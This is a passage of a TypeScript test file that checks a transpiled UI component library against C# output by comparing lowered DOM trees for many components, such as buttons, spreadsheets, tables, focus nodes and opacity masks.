/**
 * COMPONENT PARITY — the twin's OUTPUT, not its source (docs/COVERAGE-PLAN.md slice 4).
 *
 * The transpilation pins compare the twin's SOURCE against a committed module, and the Studio
 * walks run one side. Neither asks the question that matters at run time: given the same
 * component with the same arguments, does the twin LOWER to the tree C# lowers to? A twin can be
 * transpiled perfectly and still produce different DOM — a lost event handler, an attribute the
 * realizer sets on one side only, a style class whose hash drifted.
 *
 * The fixture is written by the C# ComponentParityFixtureTests (EQ_UPDATE_PARITY_FIXTURE=1) from
 * `WebRealizer.Lower`, and replayed here through `lowerVisualNode`. Both serialise the same way:
 * tag, key, text, attributes and event NAMES sorted, children in order. Events cross as names
 * because a delegate and a closure cannot be compared — but whether the handler is still THERE is
 * exactly what goes missing.
 */

import { describe, expect, it } from 'vitest';
import fixture from './component-parity.fixture.json';
import { photonTheme } from './design-system.generated';
import type { HitTestBehaviorValue } from './enums.generated';
import { lowerVisualNode } from './lowering';
import { measurePhotonText, setPhotonTheme } from './photon-context';
import { StatelessComponent } from '../core/component';
import type { HtmlNode } from '../core/types';
import { TAKES_KEY_FIRST } from '../dom/shortcuts';
import { VisualNodeComponent } from './visual-node-component';
import { Overlay } from './overlay-nodes';
import {
  AdaptiveNode,
  Adjustable,
  Anchored,
  Box,
  BoxStyle,
  Brush,
  Column,
  ContextTarget,
  Directionality,
  Draggable,
  Drawing,
  DropTarget,
  Flexible,
  DrawingPattern,
  Grid,
  GridPattern,
  GridTrack,
  ImagePattern,
  RadialExtent,
  RadialOpacityGradient,
  TileLength,
  Icon,
  IconGlyph,
  Image,
  InView,
  GradientLine,
  GradientStop,
  LinearOpacityGradient,
  Link,
  LiveRegion,
  OpacityMask,
  OpacityStop,
  MergeSemantics,
  Navigable,
  Semantics,
  ExcludeSemantics,
  VisualNode,
  LabelPart,
  LayoutId,
  DescriptionPart,
  Group,
  Pinned,
  Positioned,
  Pressable,
  Progress,
  Row,
  SafeArea,
  ScrollView,
  ShadowSpec, Border,
  Simulated,
  Spacer,
  Stack,
  StyleDiff,
  Text,
  TextEntry,
  TextRun,
  Theme,
  TransitionSpec,
  VectorDrawing,
  VectorPaint,
  VectorShape,
} from './vocabulary';
import { AnimatedBuilder } from './animated-builder-node';
import { Hero } from './hero-node';
import { CameraPreview } from './camera-preview-node';
import { CustomMultiChildLayout } from './custom-layout-nodes';
import { Focus, FocusScope } from './focus-nodes';
import { MultiChildLayoutDelegate } from './layout-delegates';
import { Listener } from './listener-node';
import { Measured } from './measured-node';
import { RawGestureDetector } from './raw-gesture-detector-node';
import { Sortable, SortableItem } from './sortable-nodes';
import { TableViewCell } from './table-nodes';
import { Color, ColorToken, CornerRadii, EdgeInsets, FontFamily, Point, SizeValue, ImageSource, SortAnnouncements, Space, SpaceScale, StyleChannels, TableRange, Transform2D, TreePlace, type AppTheme, TypeScale } from './value-types';
import { Accordion } from './components/Accordion';
import { AccordionItem } from './components/AccordionItem';
import { ContextMenu } from './components/ContextMenu';
import { TreeNode } from './components/TreeNode';
import { TreeView } from './components/TreeView';
import { Badge } from './components/Badge';
import { Card } from './components/Card';
import { Checkbox } from './components/Checkbox';
import { Chip } from './components/Chip';
import { Divider } from './components/Divider';
import { Banner } from './components/Banner';
import { Toast } from './components/Toast';
import { Stepper } from './components/Stepper';
import { Pagination } from './components/Pagination';
import { PageIndicator } from './components/PageIndicator';
import { Tooltip } from './components/Tooltip';
import { Tabs } from './components/Tabs';
import { AppBar } from './components/AppBar';
import { BottomNavigation } from './components/BottomNavigation';
import { IconButton } from './components/IconButton';
import { NavItem } from './components/NavItem';
import { SearchField } from './components/SearchField';
import { TextInput } from './components/TextInput';
import { Currency } from './components/Currency';
import { MoneyInput } from './components/MoneyInput';
import { NumberInput } from './components/NumberInput';
import { RadioGroup } from './components/RadioGroup';
import { EmptyState } from './components/EmptyState';
import { Menu } from './components/Menu';
import { MenuItem } from './components/MenuItem';
import { Dialog } from './components/Dialog';
import { DialogAction } from './components/DialogAction';
import { ListDetail } from './components/ListDetail';
import { ListItem } from './components/ListItem';
import { List } from './components/List';
import { ListView } from './components/ListView';
import { Table } from './components/Table';
import { DataTable } from './components/DataTable';
import { DataColumn } from './components/DataColumn';
import { DataRow } from './components/DataRow';
import { TableView } from './components/TableView';
import { UniformTableSpans } from './components/UniformTableSpans';
import { Spreadsheet } from './components/Spreadsheet';
import { FormulaBar } from './components/FormulaBar';
import { NameBox } from './components/NameBox';
import { StatusBar } from './components/StatusBar';
import { SheetController } from './components/SheetController';
import { CodeRange } from './components/CodeRange';
import { CodePosition } from './components/CodePosition';
import { CellRef } from './components/CellRef';
import { SheetRange } from './components/SheetRange';
import { Popover } from './components/Popover';
import { Drawer } from './components/Drawer';
import { Avatar } from './components/Avatar';
import { Button } from './components/Button';
import { ProgressBar } from './components/ProgressBar';
import { Select } from './components/Select';
import { OptionGroup } from './components/OptionGroup';
import { Switch } from './components/Switch';
import { Calendar } from './components/Calendar';
import { Markdown } from './components/Markdown';
import { dateOnly } from '../utils/datetime';
import { installCulture } from '../utils/culture';
import { calendarFormat } from './__fixtures__/calendar-format';
import calendarNames from './calendar-names.fixture.json';
import { ListTheme, SortableTheme, TableTheme } from './theme-slots';
import { TestKeyboard } from './test-keyboard';
import { withPatch } from '../eq';

setPhotonTheme(photonTheme);

// The calendar reads the culture for its names, so the twin replays under the SAME one the C#
// generator fixed — with the shipped data, which is what a server-rendered page installs.
installCulture('en-US', 'en-US', {}, calendarFormat(calendarNames['en-US']));

const lower = (node: unknown): HtmlNode =>
  // A bridge renders itself, in its own theme, as the C# `VisualNodeComponent.Render` does (review of #2315).
  node instanceof VisualNodeComponent
    ? node.render()
    : node instanceof InDocument
      ? node.render()
      : lowerVisualNode(node as never, {
    textPrimary: photonTheme.textPrimary,
    // The runtime's own measurer, as every page's context carries it: a spreadsheet sizes its row
    // numbers with it (happy-dom has no canvas, so it answers 0 and the column keeps its floor).
    componentContext: { theme: photonTheme, typeScale: TypeScale.none, measureText: measurePhotonText },
  });

/**
 * The same names the C# side builds, with the same arguments — and the same PRESSES. A press is
 * the index of a click handler in the lowered tree, in document order, invoked between one frame
 * and the next: the index means the same control on both sides because both walk the tree the
 * same way. A component with no presses is one frame.
 */
/** A sheet whose B2 is being edited from its value, with part of the entry selected (C# twin: Editing). */
/** The C# `NamedNothing`: a name box given the keyboard, B0 typed into it and Enter pressed. */
function namedNothing(): SheetController {
  const sheet = new SheetController(30, 6);
  const box = sheet.nameBox as unknown as {
    handleText(text: string): boolean;
    handleKey(key: string, modifiers: number, convention: string, clipboard: unknown): boolean;
  };
  TestKeyboard.on(sheet.nameBox.focusNode);
  box.handleText('B0');
  box.handleKey('Enter', 0, 'standard', null);
  return sheet;
}

function editing(): SheetController {
  const sheet = new SheetController(30, 6);
  sheet.document.setCell(new CellRef(1, 1), 'Budget');
  sheet.selection = new SheetRange(new CellRef(1, 1));
  sheet.beginEdit('Budget', 'edit');
  sheet.entry.selection = new CodeRange(new CodePosition(0, 2), new CodePosition(0, 5));
  return sheet;
}

/** A sheet whose B2:B4 holds two numbers and a word, selected, in add mode. */
function summing(first = '7.01', second = '14.02', third = 'text'): SheetController {
  const sheet = new SheetController(30, 6);
  sheet.document.setCell(new CellRef(1, 1), first);
  sheet.document.setCell(new CellRef(2, 1), second);
  sheet.document.setCell(new CellRef(3, 1), third);
  sheet.selection = new SheetRange(new CellRef(1, 1), new CellRef(3, 1));
  sheet.handleKey('F8', 1, 'standard', null);
  return sheet;
}

/** The C# `Sheet`: a spreadsheet whose A1 is a word and B2 a number, B2:C3 selected. */
function spreadsheet(): unknown {
  const sheet = new SheetController(30, 6);
  sheet.document.setCell(new CellRef(0, 0), 'Ledger');
  sheet.document.setCell(new CellRef(1, 1), '42');
  sheet.selection = new SheetRange(new CellRef(1, 1), new CellRef(2, 2));
  return new Spreadsheet(sheet, SizeValue.fill, SizeValue.fixed(240));
}

/** A `Listener` over a box, with only how it is hit, whether it holds the pointer and a trackpad's gesture stated. */
function heard(
  behavior: HitTestBehaviorValue,
  holdsPointer = false,
  onPointerPanZoomUpdate: (() => void) | null = null,
): unknown {
  return new Listener(
    new Box(new BoxStyle({ height: 40 })),
    null,
    null,
    null,
    null,
    null,
    null,
    null,
    onPointerPanZoomUpdate,
    null,
    behavior,
    holdsPointer,
  );
}

/** The C# `UnlabelledGroup`: a table view of three rows and two columns with no label and no role. */
function unlabelledGroup(): unknown {
  return new TableView(
    new UniformTableSpans(3, 28),
    new UniformTableSpans(2, 96),
    (row: number, column: number) => new Text(`${row}:${column}`, 'caption', photonTheme.textPrimary),
  );
}

/** The C# `Unlabelled`: a table of three rows and two columns with no label. */
function unlabelled(): unknown {
  return new TableView(
    new UniformTableSpans(3, 28),
    new UniformTableSpans(2, 96),
    (row: number, column: number) => new Text(`${row}:${column}`, 'caption', photonTheme.textPrimary),
    0,
    0,
    3,
    undefined,
    undefined,
    null,
    null,
    null,
    null,
    null,
    true,
    null,
    'table',
  );
}

/** The C# `TableAs`: a table or a grid of six rows and four columns, its first row and column pinned and
 * their headers, the corner among the columns' headers, the cell of row 4 and column 3 empty, rows 2 and 3
 * of column 2 selected and the one of row 3 current. */
function tableAs(role: 'table' | 'grid'): unknown {
  return new TableView(
    new UniformTableSpans(6, 28),
    new UniformTableSpans(4, 96),
    (row: number, column: number) =>
      row === 4 && column === 3 ? null : new Text(`${row}:${column}`, 'caption', photonTheme.textPrimary),
    1,
    1,
    3,
    undefined,
    undefined,
    null,
    null,
    null,
    null,
    'ledger',
    true,
    null,
    role,
    (row: number, column: number) => (row === 0 ? 'columnHeader' : column === 0 ? 'rowHeader' : 'cell'),
    (row: number, column: number) => column === 2 && row >= 2 && row <= 3,
    new TableRange(3, 2),
  );
}

function cases(): Record<string, { node: unknown; presses: number[] }> {
  const column = (gap: number, ...children: unknown[]) => {
    const node = new Column(gap);
    for (const child of children) node.add(child as never);
    return node;
  };
  const filling = (child: unknown) => {
    const node = new Row(0, 'start', 'center', false, null, null, { width: SizeValue.fill, height: SizeValue.fill });
    node.add(child as never);
    return node;
  };
  const line = (wrap: boolean, ...children: unknown[]) => {
    const node = new Row(0, 'start', 'center', wrap);
    for (const child of children) node.add(child as never);
    return node;
  };
  // A row of one cell, under a key (C# GridRow).
  const gridRow = (key: string | null, cell: string) => {
    const row = new Row(0, undefined, undefined, undefined, undefined, undefined, (key ? { key } : {}) as never);
    row.add(
      new Pressable(new Text(cell, 'bodyM', photonTheme.textPrimary) as never, () => undefined, cell, null, false, null, 'gridCell') as never,
    );
    return row;
  };
  const word = (text: string) => new Text(text, 'bodyM', photonTheme.textPrimary);
  const keyed = <T extends object>(key: string, node: T): T => Object.assign(node, { key });
  const stacked = (...layers: unknown[]) => {
    const node = new Stack();
    for (const layer of layers) node.add(layer as never);
    return node;
  };
  // The delegate is the browser's alone, after the pass: what both producers write is the children in their wrappers.
  const placed = (...children: LayoutId[]) => {
    const node = new CustomMultiChildLayout(new (class extends MultiChildLayoutDelegate {})());
    for (const child of children) node.add(child as never);
    return node;
  };
  // C# `Brush.Linear(GradientDirection.ToRight, from, to)`, with the conversions eqc writes.
  const toRight = (from: ColorToken, to: ColorToken) =>
    Brush.linear(
      GradientLine.fromGradientDirection('toRight'),
      [GradientStop.fromColorToken(from), GradientStop.fromColorToken(to)],
    );
  const still = (node: unknown) => ({ node, presses: [] });
  const body = (words: string) => new Text(words, 'bodyM', photonTheme.textPrimary);
  const ticked = () => new Pressable(line(false), () => {}, null, true, false, null, 'checkbox');
  // The C# Setting: a part that names a switch, one that describes it, and the switch.
  const setting = () =>
    line(false, new LabelPart(body('Wi-Fi')), new DescriptionPart(body('Connects by itself')), ticked());
  // The C# Cells: a table of one column, a cell a row.
  const cells = (...held: unknown[]) =>
    new TableView(
      new UniformTableSpans(held.length, 40),
      new UniformTableSpans(1, 300),
      (row: number) => held[row] as never,
      0,
      0,
      3,
      SizeValue.fixed(400),
      SizeValue.fixed(200),
      null,
      null,
      null,
      null,
      null,
      true,
      null,
      'table',
    );
  // The C# NamedByItsPart: a container a part inside it names, beside words of its own.
  const namedByItsPart = (container: (content: never) => unknown) =>
    line(
      false,
      container(
        column(
          8,
          new LabelPart(new Text('Plan', 'label', photonTheme.textPrimary)),
          new Text('Monthly', 'bodyM', photonTheme.textPrimary),
        ) as never,
      ),
      new Text('Billing', 'bodyM', photonTheme.textPrimary),
    ) as never;
  const radios = (content: never) => new Adjustable(content, () => {}, null, 'radiogroup');
  // The C# CollapsedBoxes: a collapsing header over a box that names every member a collapsed look can, over a resting
  // look of its own and a transition that must leave the named members out, and a fill with a hover.
  const collapsedBoxes = (simulated: boolean) => {
    const header = new Pinned(
      column(
        0,
        new Box(
          new BoxStyle({
            width: 96,
            height: 96,
            opacity: 0.8,
            background: photonTheme.surface,
            transition: new TransitionSpec(StyleChannels.colors | StyleChannels.opacity | StyleChannels.transform),
            shadows: [new ShadowSpec(0, 2, 4, 0, photonTheme.border)],
            border: new Border(1, photonTheme.border),
            scrolled: new StyleDiff({ opacity: 0.3 }),
            collapsed: new StyleDiff({
              opacity: 0,
              background: photonTheme.surfaceSubtle,
              foreground: photonTheme.textPrimary,
              border: new Border(1, photonTheme.focusRing),
              backdropBlur: 12,
              transform: new Transform2D(0, -8, 90, 0.5, 0.5),
              shadows: [new ShadowSpec(0, 4, 8, 0, photonTheme.focusRing), new ShadowSpec(0, 1, 2, 3, photonTheme.border)],
            }),
          }),
        ),
        new Box(
          new BoxStyle({
            width: 80,
            height: 32,
            background: photonTheme.surfaceSubtle,
            collapsed: new StyleDiff({ background: photonTheme.surface, elevation: 2 }),
            hover: new StyleDiff({ background: photonTheme.surfaceHighlight }),
          }),
        ),
      ),
      0,
      { collapseExtent: 144 },
    );
    return simulated ? new Simulated(1, header) : header;
  };
  // The C# ControlStates: a raised surface with a hover, a focus and a press, and its pressed fill.
  const controlStates = () =>
    new Pressable(
      new Box(
        new BoxStyle({
          width: 40,
          height: 40,
          background: photonTheme.surface,
          elevation: 2,
          hover: new StyleDiff({ elevation: 3 }),
          focus: new StyleDiff({ border: new Border(2, photonTheme.focusRing), opacity: 0.95 }),
          pressed: new StyleDiff({
            transform: Transform2D.scale(0.985),
            elevation: 1,
            background: photonTheme.surfaceSubtle,
          }),
        }),
      ),
      () => {},
    );
  // The C# NestedControlStates: a control holding another (#616).
  const nestedControlStates = () =>
    new Pressable(
      new Box(
        new BoxStyle({
          width: 80,
          height: 48,
          background: photonTheme.surface,
          focus: new StyleDiff({ opacity: 0.9 }),
          pressed: new StyleDiff({ background: photonTheme.surfaceSubtle }),
        }),
        controlStates(),
      ),
      () => {},
    );
  // The C# LiftCard of the pressable-through-wrappers case.
  const liftCard = () =>
    new Box(new BoxStyle({ width: 40, height: 40, background: photonTheme.surface }));
  // The C# HoverLift: every shadow part, a pattern layer and a resting transform at its base, and
  // a hover and a focus that change each of them (#504).
  const hoverLift = () =>
    new Box(
      new BoxStyle({
        width: 40,
        height: 40,
        background: Brush.layered([Brush.solid(photonTheme.surface), new GridPattern(16, photonTheme.border)]),
        elevation: 1,
        shadows: [
          new ShadowSpec(-6, 0, 24, 0, photonTheme.focusRing),
          new ShadowSpec(0, 2, 4, 0, photonTheme.border),
          new ShadowSpec(0, 0, 0, 0, photonTheme.border),
          withPatch(new ShadowSpec(0, 1, 0, 0, photonTheme.surfaceSubtle), { inner: true }),
        ],
        transform: Transform2D.rotate(2),
        hover: new StyleDiff({
          elevation: 3,
          shadows: [new ShadowSpec(0, 4, 32, 2, photonTheme.focusRing)],
          transform: Transform2D.translate(0, -2),
          background: Brush.layered([
            Brush.solid(photonTheme.surface),
            new GridPattern(16, photonTheme.border),
            toRight(photonTheme.surfaceSubtle, photonTheme.surface),
          ]),
          backdropBlur: 8,
          opacity: 0.9,
        }),
        focus: new StyleDiff({ elevation: 0, transform: Transform2D.scale(1) }),
      }),
    );
  // The C# TileArt of the pattern cases: a solid shape, an inherited one at 55% and a two-stop run.
  const tileArt = new VectorDrawing(0, 0, 24, 16, [
    new VectorShape('M0 0H12V8H0Z', VectorPaint.solid(Color.fromRgb(0xc8, 0x79, 0x6b))),
    new VectorShape('M12 0H24V8H12Z', new VectorPaint('inherit', { r: 0, g: 0, b: 0, a: Math.round(255 * 0.55) })),
    new VectorShape(
      'M0 8H24V16H0Z',
      VectorPaint.gradients('linearGradient', {
        x1: 0,
        y1: 0,
        x2: 1,
        y2: 0,
        radius: 0,
        userSpace: false,
        stops: [
          { offset: 0, color: Color.fromRgb(255, 0, 0) },
          { offset: 1, color: Color.fromRgb(0, 0, 255) },
        ],
      }),
    ),
  ]);
  // The C# BoxPatterns and BoxPatternThemed (#1937).
  const boxPatterns = () =>
    new Box(
      new BoxStyle({
        width: 320,
        height: 200,
        border: new Border(2, photonTheme.border),
        background: Brush.layered([
          withPatch(new GridPattern(24, photonTheme.border, 2), { area: 'border', clipTo: 'padding', attachment: 'window' }),
          withPatch(new DrawingPattern(tileArt, TileLength.fraction(0.25), 40, new ColorToken(Color.fromRgb(0x33, 0x44, 0x55))), {
            horizontalRepeat: 'once',
            verticalRepeat: 'spaced',
            anchor: new Point(0.5, 1),
            offset: new Point(12, -8),
            area: 'content',
            clipTo: 'padding',
            attachment: 'window',
            opacity: 0.5,
          }),
          withPatch(new ImagePattern('img/a"b.png', undefined, undefined), {
            fit: 'cover',
            horizontalRepeat: 'fitted',
            anchor: new Point(1, 0),
            area: 'border',
            clipTo: 'content',
          }),
          Brush.radial(
            new Point(0.5, 0.5),
            RadialExtent.dp(200, 120),
            [GradientStop.fromColorToken(photonTheme.colors('info').base), GradientStop.fromColorToken(new ColorToken(Color.transparent))],
          ),
          toRight(photonTheme.scrim, new ColorToken(Color.transparent)),
        ]),
      }),
    );
  const boxPatternThemed = () =>
    new Box(
      new BoxStyle({
        width: 320,
        height: 200,
        background: Brush.layered([
          new DrawingPattern(tileArt, 48),
          new DrawingPattern(tileArt, 48, undefined, photonTheme.textMuted),
          withPatch(new ImagePattern('img/linen.png', 120, undefined), { darkSource: 'img/linen-dark.png' }),
        ]),
      }),
    );
  return {
    text: still(new Text('hello', 'bodyM', photonTheme.textPrimary)),
    'button-primary': still(new Button(VisualNode.fromString('Save'))),
    'button-ghost-small': still(new Button(VisualNode.fromString('Cancel'), 'ghost', 'small')),
    'switch-on': still(new Switch(true)),
    'switch-off': still(new Switch(false)),
    'progress-determinate': still(new ProgressBar(0.42)),
    'progress-indeterminate': still(new ProgressBar()),
    avatar: still(new Avatar(VisualNode.fromString('EM'), 'large', 'Edgar')),
    'avatar-empty-initials': still(new Avatar(VisualNode.fromString(''), 'large')),
    'column-of-text': still(
      column(
        12,
        new Text('one', 'bodyM', photonTheme.textPrimary),
        new Text('two', 'label', photonTheme.textPrimary),
      ),
    ),
    'button-in-column': still(column(8, new Button(VisualNode.fromString('A')), new Button(VisualNode.fromString('B'), 'outline'))),
    'capped-scroller': still(
      new Box(
        new BoxStyle({ width: SizeValue.fill, maxHeight: 120 }),
        new ScrollView(
          column(
            8,
            new Text('one', 'bodyM', photonTheme.textPrimary),
            new Text('two', 'bodyM', photonTheme.textPrimary),
          ),
        ),
      ),
    ),
    'least-height-filled': still(
      new Box(
        new BoxStyle({ width: SizeValue.fill, minHeight: 60, hover: new StyleDiff({ background: photonTheme.surfaceSubtle }) }),
        filling(new Text('one', 'bodyM', photonTheme.textPrimary)),
      ),
    ),
    'least-height-control': still(
      new Box(new BoxStyle({ minHeight: 60 }), new Pressable(new Box(new BoxStyle({ width: 40, height: SizeValue.fill })), () => {}, 'Press')),
    ),
    'least-height-arms': still(
      new Box(
        new BoxStyle({ minHeight: 60 }),
        new AdaptiveNode(
          filling(new Text('one', 'bodyM', photonTheme.textPrimary)),
          new Row(0, 'start', 'center', false, null, null, { height: SizeValue.fill }),
          new Link('/one', new Box(new BoxStyle({ width: 40, height: SizeValue.fill }))),
        ),
      ),
    ),
    'least-height-arms-that-hug': still(
      new Box(
        new BoxStyle({ minHeight: 60, maxHeight: 120 }),
        new AdaptiveNode(
          new Row(0),
          new Box(new BoxStyle({ clip: true }), new Text('one', 'bodyM', photonTheme.textPrimary)),
          filling(new Text('one', 'bodyM', photonTheme.textPrimary)),
        ),
      ),
    ),
    'capped-arms': still(
      new Box(
        new BoxStyle({ maxHeight: 120, padding: EdgeInsets.all(8), border: new Border(1, photonTheme.border) }),
        new AdaptiveNode(
          new Pressable(new Text('one', 'bodyM', photonTheme.textPrimary), () => {}, 'Press'),
          new Box(new BoxStyle({ clip: true, maxHeight: 300 }), new Text('one', 'bodyM', photonTheme.textPrimary)),
          filling(new Text('one', 'bodyM', photonTheme.textPrimary)),
        ),
      ),
    ),
    'capped-arms-within-steps': still(
      new Box(
        new BoxStyle({ maxHeight: 120, padding: new EdgeInsets(0, S4, 0, TWICE_S2), border: new Border(1, photonTheme.border) }),
        new AdaptiveNode(
          new Box(new BoxStyle({ clip: true, maxHeight: 300 }), new Text('one', 'bodyM', photonTheme.textPrimary)),
          filling(new Text('one', 'bodyM', photonTheme.textPrimary)),
        ),
      ),
    ),
    'capped-arms-of-the-window': still(
      new Box(
        new BoxStyle({ maxHeight: SizeValue.windowMinus(88) }),
        new AdaptiveNode(
          new Box(new BoxStyle({ height: SizeValue.windowMinus(0) })),
          new Overlay(new Text('Saved', 'bodyM', photonTheme.textPrimary)),
          filling(new Text('one', 'bodyM', photonTheme.textPrimary)),
        ),
      ),
    ),
    'filling-box-arms': still(
      new Box(
        new BoxStyle({ height: SizeValue.fill, minHeight: 60 }),
        new AdaptiveNode(
          new Link('/one', new Text('one', 'bodyM', photonTheme.textPrimary)),
          new Box(new BoxStyle({ clip: true }), new Text('one', 'bodyM', photonTheme.textPrimary)),
          filling(new Text('one', 'bodyM', photonTheme.textPrimary)),
        ),
      ),
    ),
    'capped-box-that-is-filled': still(
      new Box(
        new BoxStyle({ maxHeight: 120 }),
        new Box(new BoxStyle({ height: SizeValue.fill }), new ScrollView(new Text('one', 'bodyM', photonTheme.textPrimary))),
      ),
    ),
    'filled-scrollers': still(
      new ScrollView(
        new ScrollView(new Box(new BoxStyle({ width: 40 })), 'horizontal', { fillViewport: true }),
        'vertical',
        { height: 120, fillViewport: true },
      ),
    ),
    'box-hover-lift': still(hoverLift()),
    // SimulatedState.Hovered | SimulatedState.Focused
    'box-hover-lift-simulated': still(new Simulated(1 | 4, hoverLift())),
    'box-patterns': still(boxPatterns()),
    'box-pattern-themed': still(boxPatternThemed()),
    'control-states': still(controlStates()),
    // SimulatedState.Pressed | SimulatedState.Focused
    'control-states-simulated': still(new Simulated(2 | 4, controlStates())),
    'control-states-disabled-simulated': still(
      new Simulated(
        2 | 4,
        new Pressable(controlStates().child, () => {}, null, null, true),
      ),
    ),
    'nested-control-simulated': still(new Simulated(2 | 4, nestedControlStates())),
    'lent-pressable-focused-simulated': still(
      new Simulated(4, new Pressable(new IconButton(new Icon(IconGlyph.fromIcons('info')), 'Help'), () => {})),
    ),
    'draggable-open': still(
      new Draggable(
        new Box(
          new BoxStyle({
            width: 40,
            height: 40,
            background: photonTheme.surface,
            transform: Transform2D.scale(0.5),
            transition: new TransitionSpec(StyleChannels.colors),
            hover: new StyleDiff({ transform: Transform2D.translate(0, -2) }),
          }),
        ),
        () => {}, 'horizontal', -80, 0, -80),
    ),
    // What only the SDK draws or hears follows the direction (C# twin, #1569): a glyph that matches the
    // direction turns through the sign the nearest [dir] sets, and a horizontal rest is written toward the end.
    'icon-matching-glyph-rtl': still(new Directionality('rightToLeft', new Icon(IconGlyph.fromIcons('chevronLeft')))),
    'icon-pack-glyph-rtl': still(
      new Directionality(
        'rightToLeft',
        new Icon(new IconGlyph('arrowLeft', 'M19 12H5m7-7-7 7 7 7', 'stroke')),
      ),
    ),
    'draggable-rest-px-rtl': still(
      new Directionality(
        'rightToLeft',
        new Draggable(
          new Box(new BoxStyle({ width: 40, height: 40, background: photonTheme.surface })),
          () => {}, 'horizontal', -96, 0, -96),
      ),
    ),
    'draggable-rest-normalized-rtl': still(
      new Directionality(
        'rightToLeft',
        new Draggable(
          new Box(new BoxStyle({ width: 40, height: 40, background: photonTheme.surface })),
          () => {}, 'horizontal', 0, 1, 0.25, null, true),
      ),
    ),
    'draggable-rest-vertical-rtl': still(
      new Directionality(
        'rightToLeft',
        new Draggable(
          new Box(new BoxStyle({ width: 40, height: 40, background: photonTheme.surface })),
          () => {}, 'vertical', 0, 100, 40),
      ),
    ),
    'drop-target': still(new DropTarget(new Box(new BoxStyle({ width: SizeValue.fill, height: 40 })), () => {})),
    'drop-target-disabled': still(
      new DropTarget(new Box(new BoxStyle({ height: 40 })), () => {}, null, false),
    ),
    'context-target': still(new ContextTarget(new Box(new BoxStyle({ width: SizeValue.fill, height: 40 })), () => {})),
    'context-target-disabled': still(
      new ContextTarget(new Box(new BoxStyle({ height: 40 })), () => {}, false),
    ),
    listener: still(new Listener(new Box(new BoxStyle({ width: SizeValue.fill, height: 40 })))),
    'listener-opaque': still(heard('opaque')),
    'listener-translucent': still(heard('translucent')),
    'listener-holds': still(heard('deferToChild', true)),
    'listener-pan-zoom': still(heard('deferToChild', false, () => {})),
    'raw-gesture-detector': still(new RawGestureDetector(new Box(new BoxStyle({ width: SizeValue.fill, height: 40 })), [])),
    focus: still(new Focus(new Box(new BoxStyle({ width: SizeValue.fill, height: 40 })))),
    'focus-around-a-control': still(new Focus(new Pressable(new Box(new BoxStyle({ width: 40, height: 40 })), () => {}))),
    // A field that asks for the keyboard, and a focus around a control nobody can use now (#1900, C# cases of the same names).
    'focus-autofocus-on-a-field': still(new Focus(new TextEntry('', null, 'Name'), null, true)),
    'focus-autofocus-on-a-field-that-may-not-take-it': still(new Focus(new TextEntry('', null, 'Name'), null, true, null, false)),
    'focus-around-a-disabled-field': still(new Focus(new TextEntry('', null, 'Name', null, true))),
    'focus-around-a-disabled-button': still(
      new Focus(new Pressable(new Box(new BoxStyle({ width: 40, height: 40 })), () => {}, null, null, true)),
    ),
    'focus-around-a-disabled-tree-item': still(
      new Focus(
        new Pressable(new Box(new BoxStyle({ width: 40, height: 40 })), () => {}, null, null, true, null, 'treeItem', true, false,
          new TreePlace(1, 1, 1)),
      ),
    ),
    'focus-scope': still(new FocusScope(new Box(new BoxStyle({ width: SizeValue.fill, height: 40 })))),
    'focus-that-may-not-take-the-focus': still(new Focus(new Box(new BoxStyle({ width: SizeValue.fill, height: 40 })), null, false, null, false)),
    // A subtree faded along a gradient (#1938): the C# cases of the same names, written by `opacityGradientCss`.
    'opacity-mask-linear': still(
      new OpacityMask(new LinearOpacityGradient(135, [new OpacityStop(0, 1), new OpacityStop(1, 0)]), new Box(new BoxStyle({ width: SizeValue.fill, height: 40 }))),
    ),
    'opacity-mask-radial-hero': still(
      new OpacityMask(
        new RadialOpacityGradient(new Point(0.7, 0.35), RadialExtent.fraction(0.7, 0.7), [new OpacityStop(0.35, 1), new OpacityStop(0.76, 0)]),
        new Box(new BoxStyle({ width: SizeValue.fill, maxWidth: 320, height: SizeValue.fill })),
      ),
    ),
    'opacity-mask-closest-side': still(
      new OpacityMask(
        new RadialOpacityGradient(new Point(0.5, 0.5), RadialExtent.closestSide, [new OpacityStop(0, 1), new OpacityStop(1, 0)]),
        new Box(new BoxStyle({ width: 120, height: 80 })),
      ),
    ),
    'opacity-mask-farthest-side': still(
      new OpacityMask(
        new RadialOpacityGradient(new Point(0.2, 0.9), RadialExtent.farthestSide, [new OpacityStop(0, 1), new OpacityStop(1, 0)]),
        new Box(new BoxStyle({ width: 120, height: 80 })),
      ),
    ),
    'opacity-mask-closest-corner': still(
      new OpacityMask(
        new RadialOpacityGradient(new Point(0.25, 0.5), RadialExtent.closestCorner, [new OpacityStop(0, 1), new OpacityStop(1, 0)]),
        new Box(new BoxStyle({ width: 120, height: 80 })),
      ),
    ),
    'opacity-mask-farthest-corner': still(
      new OpacityMask(
        new RadialOpacityGradient(new Point(0.5, 0.5), new RadialExtent(), [new OpacityStop(0.055, 1), new OpacityStop(0.325, 0.2)]),
        new Box(new BoxStyle({ width: 120, height: 80 })),
      ),
    ),
    'opacity-mask-dp-single-stop': still(
      new OpacityMask(
        new RadialOpacityGradient(new Point(0.5, 0.5), RadialExtent.dp(120, 80.5), [new OpacityStop(0.3, 0.5)]),
        new Box(new BoxStyle({ width: 120, height: 80 })),
      ),
    ),
    'opacity-mask-resolved-stops': still(
      new OpacityMask(
        new LinearOpacityGradient(90, [new OpacityStop(0.6, 1), new OpacityStop(0.3, 0)]),
        new Box(new BoxStyle({ width: 120, height: 80 })),
      ),
    ),
    'opacity-mask-hard-step': still(
      new OpacityMask(
        new LinearOpacityGradient(200.5, [new OpacityStop(0, 1), new OpacityStop(0.5, 0.75), new OpacityStop(0.5, 0.25), new OpacityStop(1, 0)]),
        new Box(new BoxStyle({ width: 120, height: 80 })),
      ),
    ),
    'anchored-at': still(
      new Anchored(new Box(new BoxStyle({ width: 200, height: 40 })), new Box(new BoxStyle({ width: 120, height: 80 })), 'bottomStart', new Point(120, 30), 4, true),
    ),
    'pinned-scrolled': still(
      new Pinned(new Box(new BoxStyle({ height: 40 })), 0, {
        scrolledStyle: new StyleDiff({
          background: Brush.layered([
            Brush.solid(photonTheme.surface),
            toRight(photonTheme.surface, photonTheme.surfaceSubtle),
          ]),
          border: Border.only(4, 1, photonTheme.border),
          elevation: 2,
          opacity: 0.9,
          backdropBlur: 24,
          transform: Transform2D.translate(0, -2),
          shadows: [new ShadowSpec(0, 0, 12, 0, photonTheme.focusRing)],
        }),
        transition: new TransitionSpec(StyleChannels.colors),
      }),
    ),
    'header-scrolled-boxes': still(
      new Pinned(
        column(
          0,
          new Box(
            new BoxStyle({
              width: 96,
              height: 96,
